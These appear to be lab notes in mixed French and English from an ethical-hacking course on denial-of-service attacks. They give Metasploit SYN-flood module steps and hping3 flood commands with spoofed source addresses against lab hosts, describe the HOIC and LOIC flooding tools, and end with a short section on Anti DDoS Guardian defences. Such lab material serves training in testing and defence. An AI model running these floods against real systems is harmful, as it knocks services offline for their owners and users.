## Tâche 1 : effectuer une attaque DoS (inondation SYN) sur un hôte cible à l'aide de Metasploit 
* Tapez msfconsole
* tapez use auxiliaire/dos/tcp/synflood et appuyez sur Entrée pour lancer un module SYN flood. 
* Type show options and press Enter.
* set RHOST (Target IP Address) (here, 10.10.10.10)
* set RPORT 21
* set SHOST (Spoofable IP Address) (here, 10.10.10.19)
* type exploit

## Tâche 2 : effectuer une attaque DoS sur un hôte cible à l'aide de hping3 
` hping3 -S (adresse IP cible) -a (adresse IP usurpable) -p 22 --flood et appuyez sur Entrée . `

-S : définit le drapeau SYN ; -a : usurpe l'adresse IP ; -p : spécifie le port de destination ; et --flood : envoie un grand nombre de paquets.

` hping3 -d 65538 -S -p 21 --flood (Target IP Address) (ici, l'adresse IP cible est 10.10.10.10 [Windows 10] ) et appuyez sur Entrée . `

-d : spécifie la taille des données ; -S : définit le drapeau SYN ; -p : spécifie le port de destination ; et --flood : envoie un grand nombre de paquets.

` hping3 -2 -p 139 --flood (Target IP Address) (ici, l'adresse IP cible est 10.10.10.19 [Windows Server 2019] ) et appuyez sur Entrée . `

-2 : spécifie le mode UDP ; -p : spécifie le port de destination ; et --flood : envoie un grand nombre de paquets.
## Tâche 3 : effectuer une attaque DDoS à l'aide de HOIC
HOIC (High Orbit Ion Cannon) est une application de stress réseau et d'attaque DoS/DDoS. Cet outil est écrit en langage BASIC. Il est conçu pour attaquer jusqu'à 256 URL cibles simultanément. Il envoie des requêtes HTTP, POST et GET à un ordinateur qui utilise des interfaces graphiques inspirées de lulz. Il offre une inondation HTTP multithread à grande vitesse ; un système de script intégré permet le déploiement de "boosters", qui sont des scripts conçus pour contrecarrer les contre-mesures DDoS et augmenter la sortie DoS.

## Tâche 4 : effectuer une attaque DDoS à l'aide de LOIC 
LOIC (Low Orbit Ion Cannon) est une application de test de stress réseau et d'attaque DoS. Nous pouvons également l'appeler une attaque DOS basée sur les applications car elle cible principalement les applications Web. Nous pouvons utiliser LOIC sur un site cible pour inonder le serveur de paquets TCP, de paquets UDP ou de requêtes HTTP dans le but de perturber le service d'un hôte particulier. 

## Tâche 1 : Détecter et protéger contre les attaques DDoS à l'aide d'Anti DDoS Guardian
Anti DDoS Guardian est un outil de protection contre les attaques DDoS. Il protège les serveurs IIS, les serveurs Apache, les serveurs de jeux, les serveurs Camfrog, les serveurs de messagerie, les serveurs FTP, les PBX VOIP, les serveurs SIP et d'autres systèmes. Anti DDoS Guardian surveille chaque paquet entrant et sortant en temps réel. Il affiche l'adresse locale, l'adresse distante et d'autres informations de chaque flux réseau. Anti DDoS Guardian limite le nombre de flux réseau, la bande passante client, le nombre de connexions TCP simultanées du client et le taux de connexion TCP. Il limite également la bande passante UDP, le débit de connexion UDP et le débit de paquets UDP.


